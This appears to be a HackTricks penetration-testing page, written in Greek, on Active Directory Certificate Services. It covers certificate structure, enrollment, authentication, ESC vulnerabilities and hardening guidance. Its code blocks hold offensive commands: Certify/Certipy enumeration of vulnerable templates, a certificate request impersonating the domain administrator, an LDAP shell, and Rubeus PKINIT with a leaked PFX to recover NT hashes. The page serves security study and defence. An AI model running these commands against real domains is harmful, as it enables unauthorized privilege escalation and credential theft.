# <span class="translation-source-anchor" id="ad-certificates"></span>Πιστοποιητικά AD

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Εισαγωγή

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>Στοιχεία ενός πιστοποιητικού

- Το **Υποκείμενο** του πιστοποιητικού δηλώνει τον κάτοχό του.
- Ένα **Δημόσιο κλειδί** αντιστοιχίζεται με ένα ιδιωτικά διατηρούμενο κλειδί, ώστε το πιστοποιητικό να συνδέεται με τον νόμιμο κάτοχό του.
- Η **Περίοδος ισχύος**, η οποία ορίζεται από τις ημερομηνίες **NotBefore** και **NotAfter** , προσδιορίζει το χρονικό διάστημα ισχύος του πιστοποιητικού.
- Ένας μοναδικός **Σειριακός αριθμός**, ο οποίος εκδίδεται από την Αρχή Πιστοποίησης (CA), προσδιορίζει κάθε πιστοποιητικό.
- Ο **Εκδότης** αναφέρεται στην CA που εξέδωσε το πιστοποιητικό.
- Το **SubjectAlternativeName** επιτρέπει την προσθήκη επιπλέον ονομάτων για το υποκείμενο, προσφέροντας μεγαλύτερη ευελιξία στην ταυτοποίηση.
- Οι **Βασικοί περιορισμοί** προσδιορίζουν αν το πιστοποιητικό προορίζεται για CA ή για τελική οντότητα και ορίζουν περιορισμούς χρήσης.
- Οι **Εκτεταμένες χρήσεις κλειδιού (EKU)** καθορίζουν τους συγκεκριμένους σκοπούς του πιστοποιητικού, όπως η υπογραφή κώδικα ή η κρυπτογράφηση email, μέσω Αναγνωριστικών αντικειμένων (OID).
- Ο **Αλγόριθμος υπογραφής** καθορίζει τη μέθοδο υπογραφής του πιστοποιητικού.
- Η **Υπογραφή**, η οποία δημιουργείται με το ιδιωτικό κλειδί του εκδότη, εγγυάται τη γνησιότητα του πιστοποιητικού.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>Ειδικές παράμετροι

- Τα **Εναλλακτικά ονόματα υποκειμένου (SAN)** διευρύνουν τη δυνατότητα εφαρμογής ενός πιστοποιητικού σε πολλαπλές ταυτότητες, κάτι κρίσιμο για διακομιστές με πολλούς τομείς. Οι ασφαλείς διαδικασίες έκδοσης είναι ζωτικής σημασίας για την αποφυγή κινδύνων πλαστοπροσωπίας από επιτιθέμενους που παραποιούν την προδιαγραφή SAN.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Αρχές Πιστοποίησης (CA) στο Active Directory (AD)

Το AD CS αναγνωρίζει τα πιστοποιητικά CA σε ένα δάσος AD μέσω καθορισμένων κοντέινερ, καθένα από τα οποία επιτελεί διακριτό ρόλο:<sup>[[4]](#references)</sup>

- Το κοντέινερ **Certification Authorities** περιέχει αξιόπιστα πιστοποιητικά ριζικών CA.
- Το κοντέινερ **Enrolment Services** περιέχει λεπτομέρειες για τις εταιρικές CA και τα πρότυπα πιστοποιητικών τους.
- Το αντικείμενο **NTAuthCertificates** περιλαμβάνει πιστοποιητικά CA που είναι εξουσιοδοτημένα για έλεγχο ταυτότητας AD.
- Το κοντέινερ **AIA (Authority Information Access)** διευκολύνει την επικύρωση της αλυσίδας πιστοποιητικών με ενδιάμεσα πιστοποιητικά και πιστοποιητικά διασταυρούμενων CA.

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>Απόκτηση πιστοποιητικού: Ροή αιτήματος πιστοποιητικού πελάτη

1. Η διαδικασία αιτήματος ξεκινά όταν οι πελάτες εντοπίζουν μια εταιρική CA.
2. Δημιουργείται ένα CSR που περιέχει ένα δημόσιο κλειδί και άλλες λεπτομέρειες, αφού πρώτα δημιουργηθεί ένα ζεύγος δημόσιου-ιδιωτικού κλειδιού.
3. Η Αρχή Πιστοποίησης (CA) αξιολογεί το CSR με βάση τα διαθέσιμα πρότυπα πιστοποιητικών και εκδίδει το πιστοποιητικό σύμφωνα με τα δικαιώματα του προτύπου.
4. Μετά την έγκριση, η CA υπογράφει το πιστοποιητικό με το ιδιωτικό της κλειδί και το επιστρέφει στον πελάτη.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>Πρότυπα πιστοποιητικών

Ορισμένα στο AD, αυτά τα πρότυπα περιγράφουν τις ρυθμίσεις και τα δικαιώματα έκδοσης πιστοποιητικών, συμπεριλαμβανομένων των επιτρεπόμενων EKU και των δικαιωμάτων εγγραφής ή τροποποίησης, τα οποία είναι κρίσιμα για τη διαχείριση της πρόσβασης στις υπηρεσίες πιστοποιητικών.<sup>[[4]](#references)</sup>

**Η έκδοση του σχήματος του προτύπου έχει σημασία.** Τα παλαιότερα πρότυπα **v1** (για παράδειγμα, το ενσωματωμένο πρότυπο **WebServer** ) δεν διαθέτουν αρκετές σύγχρονες ρυθμίσεις επιβολής πολιτικών. Η έρευνα **ESC15/EKUwu** έδειξε ότι σε **πρότυπα v1**, ο αιτών μπορεί να ενσωματώσει στο CSR **Πολιτικές εφαρμογών/EKU** που **προτιμώνται έναντι** των EKU που έχουν ρυθμιστεί στο πρότυπο, επιτρέποντας πιστοποιητικά ελέγχου ταυτότητας πελάτη, πράκτορα εγγραφής, ή υπογραφής κώδικα με μόνο δικαιώματα εγγραφής. Προτιμήστε **πρότυπα v2/v3**, καταργήστε ή αντικαταστήστε τα προεπιλεγμένα πρότυπα v1 και περιορίστε αυστηρά τα EKU στον προβλεπόμενο σκοπό.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>Εγγραφή πιστοποιητικών

Η διαδικασία εγγραφής πιστοποιητικών ξεκινά από έναν διαχειριστή, ο οποίος **δημιουργεί ένα πρότυπο πιστοποιητικού**, το οποίο στη συνέχεια **δημοσιεύεται** από μια Εταιρική Αρχή Πιστοποίησης (CA). Έτσι το πρότυπο γίνεται διαθέσιμο για εγγραφή από τους πελάτες. Αυτό επιτυγχάνεται προσθέτοντας το όνομα του προτύπου στο πεδίο `certificatetemplates` ενός αντικειμένου του Active Directory.<sup>[[4]](#references)</sup>

Για να ζητήσει ένας πελάτης πιστοποιητικό, πρέπει να του εκχωρηθούν **δικαιώματα εγγραφής** . Τα δικαιώματα αυτά ορίζονται από περιγραφείς ασφαλείας στο πρότυπο πιστοποιητικού και στην ίδια την Εταιρική CA. Για να είναι επιτυχές ένα αίτημα, πρέπει να εκχωρηθούν δικαιώματα και στις δύο τοποθεσίες.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>Δικαιώματα εγγραφής προτύπου

Αυτά τα δικαιώματα καθορίζονται μέσω καταχωρίσεων ελέγχου πρόσβασης (ACE), οι οποίες περιγράφουν δικαιώματα όπως:<sup>[[4]](#references)</sup>

- **Certificate-Enrollment** και **Certificate-AutoEnrollment** , δικαιώματα που αντιστοιχούν σε συγκεκριμένα GUID.
- **ExtendedRights**, που παρέχει όλα τα εκτεταμένα δικαιώματα.
- **FullControl/GenericAll**, που παρέχει πλήρη έλεγχο του προτύπου.

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>Δικαιώματα εγγραφής στην Εταιρική CA

Τα δικαιώματα της CA περιγράφονται στον περιγραφέα ασφαλείας της, στον οποίο μπορείτε να αποκτήσετε πρόσβαση μέσω της κονσόλας διαχείρισης της Αρχής Πιστοποίησης. Ορισμένες ρυθμίσεις επιτρέπουν ακόμη και σε χρήστες με περιορισμένα δικαιώματα την απομακρυσμένη πρόσβαση, γεγονός που μπορεί να αποτελέσει κίνδυνο για την ασφάλεια.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>Πρόσθετοι έλεγχοι έκδοσης

Ενδέχεται να ισχύουν ορισμένοι έλεγχοι, όπως:<sup>[[4]](#references)</sup>

- **Έγκριση διαχειριστή**: Θέτει τα αιτήματα σε εκκρεμότητα μέχρι να εγκριθούν από έναν διαχειριστή πιστοποιητικών.
- **Πράκτορες εγγραφής και εξουσιοδοτημένες υπογραφές**: Καθορίζουν τον αριθμό των απαιτούμενων υπογραφών σε ένα CSR και τα απαραίτητα OID πολιτικών εφαρμογών.

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>Μέθοδοι αίτησης πιστοποιητικών

Μπορείτε να ζητήσετε πιστοποιητικά μέσω:<sup>[[4]](#references)</sup>

1. **Πρωτοκόλλου εγγραφής πιστοποιητικών πελατών των Windows** (MS-WCCE), μέσω διεπαφών DCOM.
2. **Απομακρυσμένου πρωτοκόλλου ICertPassage** (MS-ICPR), μέσω επώνυμων διοχετεύσεων ή TCP/IP.
3. Της **διαδικτυακής διεπαφής εγγραφής πιστοποιητικών**, με εγκατεστημένο τον ρόλο «Εγγραφή πιστοποιητικών μέσω Web» της Αρχής έκδοσης πιστοποιητικών.
4. Της **Υπηρεσίας εγγραφής πιστοποιητικών** (CES), σε συνδυασμό με την υπηρεσία Πολιτικής εγγραφής πιστοποιητικών (CEP).
5. Της **Υπηρεσίας εγγραφής συσκευών δικτύου** (NDES) για συσκευές δικτύου, μέσω του Απλού πρωτοκόλλου εγγραφής πιστοποιητικών (SCEP).

Οι χρήστες των Windows μπορούν επίσης να ζητήσουν πιστοποιητικά μέσω του γραφικού περιβάλλοντος (`certmgr.msc` ή `certlm.msc`) ή εργαλείων γραμμής εντολών (`certreq.exe` ή της εντολής `Get-Certificate` του PowerShell).

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>Έλεγχος ταυτότητας με πιστοποιητικό

Το Active Directory (AD) υποστηρίζει τον έλεγχο ταυτότητας με πιστοποιητικά, κυρίως μέσω των πρωτοκόλλων **Kerberos** και **Secure Channel (Schannel)** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Διαδικασία ελέγχου ταυτότητας Kerberos

Στη διαδικασία ελέγχου ταυτότητας Kerberos, το αίτημα ενός χρήστη για Ticket Granting Ticket (TGT) υπογράφεται με το **ιδιωτικό κλειδί** του πιστοποιητικού του χρήστη. Ο ελεγκτής τομέα υποβάλλει αυτό το αίτημα σε διάφορους ελέγχους, μεταξύ άλλων ως προς την **ισχύ**, την **αλυσίδα πιστοποιητικών** και την **κατάσταση ανάκλησης** του πιστοποιητικού. Οι έλεγχοι περιλαμβάνουν επίσης την επαλήθευση ότι το πιστοποιητικό προέρχεται από αξιόπιστη πηγή και την επιβεβαίωση ότι ο εκδότης περιλαμβάνεται στον **χώρο αποθήκευσης πιστοποιητικών NTAUTH**. Οι επιτυχείς έλεγχοι οδηγούν στην έκδοση ενός TGT. Το αντικείμενο **`NTAuthCertificates`** στο AD, το οποίο βρίσκεται στη διεύθυνση:

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

είναι καθοριστικής σημασίας για την εδραίωση εμπιστοσύνης στον έλεγχο ταυτότητας με πιστοποιητικό.<sup>[[4]](#references)</sup>

Μετά την εφαρμογή της ενημέρωσης **KB5014754** , ο σύγχρονος έλεγχος ταυτότητας Kerberos με πιστοποιητικά αφορά κυρίως την **ισχύ της αντιστοίχισης** και όχι απλώς τα EKU.<sup>[[2]](#references)</sup> Σε ενισχυμένα δάση:

- Ένα πιστοποιητικό που περιέχει μόνο SAN **UPN/DNS** ενδέχεται να μην επαρκεί πλέον για σύνδεση.
- Το KDC προτιμά μια **ισχυρή σύνδεση**, συνήθως την **επέκταση ασφαλείας SID** (`1.3.6.1.4.1.311.25.2`) ή μια ισχυρή ρητή αντιστοίχιση στο `altSecurityIdentities`.
- Αν το πιστοποιητικό δεν έχει ισχυρή αντιστοίχιση, οι DC καταγράφουν το **συμβάν Kdcsvc με αναγνωριστικό 39/41** στη λειτουργία συμβατότητας και απορρίπτουν τον έλεγχο ταυτότητας στη λειτουργία επιβολής.
- Σε μικτές διαδρομές επίθεσης, τα **ESC9/ESC16** έχουν σημασία, επειδή αφαιρούν την επέκταση SID από τα εκδιδόμενα πιστοποιητικά· στη συνέχεια, οι χειριστές βασίζονται σε ρητές αντιστοιχίσεις ή σε μορφές SID URL SAN, όπου το επιτρέπει η διαδρομή επίθεσης.

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Έλεγχος ταυτότητας μέσω Secure Channel (Schannel)

Το Schannel διευκολύνει τις ασφαλείς συνδέσεις TLS/SSL. Κατά τη χειραψία, ο πελάτης παρουσιάζει ένα πιστοποιητικό το οποίο, αν επικυρωθεί επιτυχώς, εξουσιοδοτεί την πρόσβαση.<sup>[[5]](#references)</sup> Η αντιστοίχιση ενός πιστοποιητικού με έναν λογαριασμό AD μπορεί να βασίζεται, μεταξύ άλλων, στη συνάρτηση **S4U2Self** του Kerberos ή στο **Εναλλακτικό όνομα θέματος (SAN)** του πιστοποιητικού.<sup>[[4]](#references)</sup>

Το Schannel αποτελεί επίσης την πρακτική εναλλακτική όταν το **PKINIT** δεν είναι διαθέσιμο. Για παράδειγμα, αν ένας ελεγκτής τομέα δεν διαθέτει κατάλληλο πιστοποιητικό **Smart Card Logon** , τα εργαλεία `certipy auth`/PKINIT ενδέχεται να μην μπορέσουν να αποκτήσουν ένα TGT, αλλά το ίδιο πιστοποιητικό μπορεί και πάλι να χρησιμοποιηθεί για έλεγχο ταυτότητας και λειτουργίες LDAP μέσω **LDAPS** ή **LDAP StartTLS** .

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>Απαρίθμηση υπηρεσιών πιστοποιητικών AD

Οι υπηρεσίες πιστοποιητικών του AD μπορούν να απαριθμηθούν μέσω ερωτημάτων LDAP, αποκαλύπτοντας πληροφορίες σχετικά με τις **Enterprise Certificate Authorities (CA)** και τις διαμορφώσεις τους. Αυτό είναι προσβάσιμο σε κάθε χρήστη που έχει πιστοποιηθεί στον τομέα, χωρίς ειδικά προνόμια.<sup>[[4]](#references)</sup> Εργαλεία όπως τα **[Certify](https://github.com/GhostPack/Certify)** και **[Certipy](https://github.com/ly4k/Certipy)** χρησιμοποιούνται για απαρίθμηση και αξιολόγηση ευπαθειών σε περιβάλλοντα AD CS.<sup>[[6]](#references)</sup>

Οι εντολές για τη χρήση αυτών των εργαλείων περιλαμβάνουν:

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Σημαίες απαρίθμησης του Certify και PKINIT με το Rubeus

Οι παρακάτω παραλλαγές εντολών του Certify διατηρούν τα ξεχωριστά φίλτρα και τις επιλογές εξόδου τους.<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Το Rubeus μπορεί επίσης να χρησιμοποιήσει ένα πιστοποιητικό PFX που προστατεύεται με κωδικό πρόσβασης για έλεγχο ταυτότητας PKINIT και να ζητήσει ένα TGT. Ο προαιρετικός διακόπτης `/getcredentials` ζητά ένα εισιτήριο υπηρεσίας U2U και επιχειρεί να ανακτήσει το NT hash του λογαριασμού:<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

Για κατάχρηση προτύπων και CA που αφορά ειδικά το ESC, ανατρέξτε στην ενότητα [Κλιμάκωση δικαιωμάτων τομέα μέσω AD CS](ad-certificates/domain-escalation.md).

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>Πρόσφατες ευπάθειες και ενημερώσεις ασφαλείας (2022–2025)

| Έτος | ID / Όνομα | Επιπτώσεις | Βασικά συμπεράσματα |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** – «Certifried» / ESC6 | *Κλιμάκωση δικαιωμάτων* μέσω πλαστογράφησης πιστοποιητικών λογαριασμών υπολογιστή κατά τη διάρκεια του PKINIT. | Η ενημέρωση κώδικα περιλαμβάνεται στις ενημερώσεις ασφαλείας της **10ης Μαΐου 2022** . Οι έλεγχοι και τα στοιχεία ελέγχου ισχυρής αντιστοίχισης εισήχθησαν μέσω του **KB5014754**· τα περιβάλλοντα θα πρέπει πλέον να βρίσκονται σε λειτουργία *Full Enforcement* .  |
| 2023 | **CVE-2023-35350 / 35351** | *Απομακρυσμένη εκτέλεση κώδικα* στους ρόλους AD CS Web Enrollment (certsrv) και CES. | Τα δημόσια PoC είναι περιορισμένα, αλλά τα ευάλωτα στοιχεία IIS είναι συχνά εκτεθειμένα εσωτερικά. Η ενημέρωση κώδικα κυκλοφόρησε στο Patch Tuesday του **Ιουλίου 2023** .  |
| 2024 | **CVE-2024-49019** – «EKUwu» / ESC15 | Σε **πρότυπα v1**, ένας αιτών με δικαιώματα εγγραφής μπορεί να ενσωματώσει **Application Policies/EKU** στο CSR, τα οποία έχουν προτεραιότητα έναντι των EKU του προτύπου, με αποτέλεσμα να εκδίδονται πιστοποιητικά για έλεγχο ταυτότητας πελάτη, ως εκπρόσωπος εγγραφής ή για υπογραφή κώδικα. | Η ενημέρωση κώδικα κυκλοφόρησε στις **12 Νοεμβρίου 2024**. Αντικαταστήστε ή υπερκαλύψτε τα πρότυπα v1 (π.χ. το προεπιλεγμένο WebServer), περιορίστε τα EKU στον επιδιωκόμενο σκοπό και περιορίστε τα δικαιώματα εγγραφής. |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Χρονοδιάγραμμα ενίσχυσης της Microsoft (KB5014754)

Η Microsoft εισήγαγε μια ανάπτυξη σε τρεις φάσεις (Συμβατότητα → Έλεγχος → Επιβολή), ώστε η ταυτοποίηση πιστοποιητικών Kerberos να απομακρυνθεί από τις αδύναμες έμμεσες αντιστοιχίσεις. Από τις **11 Φεβρουαρίου 2025**, οι ελεγκτές τομέα μεταβαίνουν αυτόματα στην **Πλήρη επιβολή** , αν δεν έχει οριστεί η τιμή μητρώου `StrongCertificateBindingEnforcement`. Η Microsoft ενημέρωσε αργότερα το χρονοδιάγραμμα, ώστε η επιστροφή στη λειτουργία συμβατότητας να παραμείνει δυνατή έως την ενημέρωση ασφαλείας της **9ης Σεπτεμβρίου 2025** .<sup>[[2]](#references)</sup> Οι διαχειριστές θα πρέπει:

1. Να εγκαταστήσουν ενημερώσεις σε όλους τους DC και τους διακομιστές AD CS (Μάιος 2022 ή νεότερη έκδοση).
2. Να παρακολουθούν τα συμβάντα με ID 39/41 για αδύναμες αντιστοιχίσεις κατά τη φάση *Ελέγχου* .
3. Να επανεκδώσουν τα πιστοποιητικά ελέγχου ταυτότητας πελάτη με τη νέα **επέκταση SID** ή να διαμορφώσουν ισχυρές μη αυτόματες αντιστοιχίσεις πριν η επιβολή αποκλείσει τις αδύναμες αντιστοιχίσεις.

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>Σημειώσεις για χειριστές σε ενισχυμένα δάση

- Το **ESC1/ESC6 από μόνο του δεν είναι πλέον όλη η ιστορία** σε περιβάλλοντα του 2025 και μεταγενέστερα. Αν ζητήσετε πιστοποιητικό για άλλη αρχή, συνήθως χρειάζεστε επίσης ένα ισχυρό τεκμήριο αντιστοίχισης, όπως την επέκταση SID ή μια ρητή αντιστοίχιση.
- Το **ESC15 (EKUwu)** έχει κυρίως αξία σε περιβάλλοντα χωρίς ενημερώσεις, επειδή μετατρέπει ακίνδυνα πρότυπα **v1** , όπως το **WebServer** , σε πιστοποιητικά που επιτρέπουν έλεγχο ταυτότητας ή λειτουργούν ως παράγοντας εγγραφής, εισάγοντας **Πολιτικές εφαρμογών**. Το Kerberos PKINIT εξακολουθεί να αξιολογεί τα EKU, αλλά το **LDAP Schannel** λαμβάνει επίσης υπόψη τις Πολιτικές εφαρμογών, γεγονός που διατηρεί σχετική την κατάχρηση μέσω LDAP.<sup>[[1]](#references)</sup>
- Το **ESC16** είναι ρύθμιση σε επίπεδο CA: αν η CA απενεργοποιήσει καθολικά την επέκταση ασφαλείας SID, κάθε πιστοποιητικό που εκδίδεται καταφεύγει σε ασθενέστερη συμπεριφορά αντιστοίχισης, εκτός αν η αλυσίδα επίθεσης εισαγάγει SID με άλλη υποστηριζόμενη μορφή.
- Τα δικαιώματα **ESC7 είναι διακριτά:** η εκχώρηση `ManageCA` σε μια CA μπορεί να επιτρέψει αλλαγές σε ρυθμίσεις όπως η `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6), ενώ το `ManageCertificates` διέπει την έγκριση αιτημάτων. Μια ρητή άρνηση στα δικαιώματα διαχειριστή πιστοποιητικών μπορεί να αποκλείσει αυτήν τη διαδρομή έγκρισης ακόμη κι αν υπάρχει επίσης εκχώρηση Allow· αξιολογήστε την πραγματική ACL της CA πριν συνδυάσετε ρυθμίσεις και πρότυπα. Δείτε την [αξιολόγηση ACL CA της Microsoft](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting).

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>Βελτιώσεις εντοπισμού και ενίσχυσης

* Ο **αισθητήρας AD CS του Defender for Identity (2023-2024)** εμφανίζει πλέον αξιολογήσεις κατάστασης για τα ESC1-ESC8/ESC11 και δημιουργεί ειδοποιήσεις σε πραγματικό χρόνο, όπως η *«Έκδοση πιστοποιητικού ελεγκτή τομέα για μη ελεγκτή τομέα»* (ESC8) και η *«Αποτροπή εγγραφής πιστοποιητικών με αυθαίρετες Πολιτικές εφαρμογών»* (ESC15). Βεβαιωθείτε ότι οι αισθητήρες έχουν εγκατασταθεί σε όλους τους διακομιστές AD CS, για να επωφεληθείτε από αυτούς τους εντοπισμούς.<sup>[[3]](#references)</sup>
* Απενεργοποιήστε ή περιορίστε αυστηρά την επιλογή **«Να παρέχεται στο αίτημα»** σε όλα τα πρότυπα· προτιμήστε ρητά καθορισμένες τιμές SAN/EKU.
* Καταργήστε τις επιλογές **Οποιοσδήποτε σκοπός** ή **Χωρίς EKU** από τα πρότυπα, εκτός αν είναι απολύτως απαραίτητες (αντιμετωπίζει σενάρια ESC2).
* Απαιτήστε **έγκριση διαχειριστή** ή ειδικές ροές εργασιών παράγοντα εγγραφής για ευαίσθητα πρότυπα (π.χ. WebServer / CodeSigning).
* Περιορίστε την εγγραφή μέσω web (`certsrv`) και τα τελικά σημεία CES/NDES σε αξιόπιστα δίκτυα ή πίσω από έλεγχο ταυτότητας με πιστοποιητικό πελάτη.
* Επιβάλετε κρυπτογράφηση εγγραφής RPC (`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`) για τον μετριασμό του ESC11 (αναμετάδοση RPC). Η σημαία είναι **ενεργοποιημένη από προεπιλογή**, αλλά συχνά απενεργοποιείται για παλαιότερα προγράμματα-πελάτες, ανοίγοντας ξανά τον κίνδυνο αναμετάδοσης.
* Ασφαλίστε τα **σημεία τελικού ελέγχου εγγραφής που βασίζονται στο IIS** (CES/Certsrv): απενεργοποιήστε το NTLM όπου είναι δυνατόν ή απαιτήστε HTTPS + Extended Protection για να αποκλείσετε τις αναμεταδόσεις ESC8.

Αξιολογήστε το ESC11 στον κεντρικό υπολογιστή που εκτελεί την CA, ο οποίος μπορεί να είναι διακομιστής-μέλος του τομέα και όχι ελεγκτής τομέα. Διαβάστε το `InterfaceFlags` της ενεργής CA κάτω από το `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration`· μια μη αναγνώσιμη ή απούσα τιμή αποτελεί άγνωστο αποτέλεσμα και όχι απόδειξη ότι η κρυπτογράφηση RPC είναι απενεργοποιημένη. Ένα μη ορισμένο bit `IF_ENFORCEENCRYPTICERTREQUEST` αποτελεί ένδειξη ρύθμισης που εξακολουθεί να απαιτεί ένα προσβάσιμο τελικό σημείο RPC εγγραφής, διαπιστευτήρια που μπορούν να εξαναγκαστούν και ένα κατάλληλο πρότυπο πιστοποιητικού. Για το ESC8, μια πρόκληση HTTP NTLM από μόνη της δεν αρκεί: επιβεβαιώστε ότι υπάρχει λειτουργικό τελικό σημείο εγγραφής.

---

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [EKUwu: Όχι απλώς άλλο ένα AD CS ESC](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754: Αλλαγές στον έλεγχο ταυτότητας βάσει πιστοποιητικών σε ελεγκτές τομέα Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [Αξιολογήσεις της στάσης ασφαλείας πιστοποιητικών - Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Certified Pre-Owned: Κατάχρηση των Υπηρεσιών Πιστοποιητικών Active Directory](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [Τι είναι ο έλεγχος ταυτότητας πελάτη SSL/TLS και πώς λειτουργεί;](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
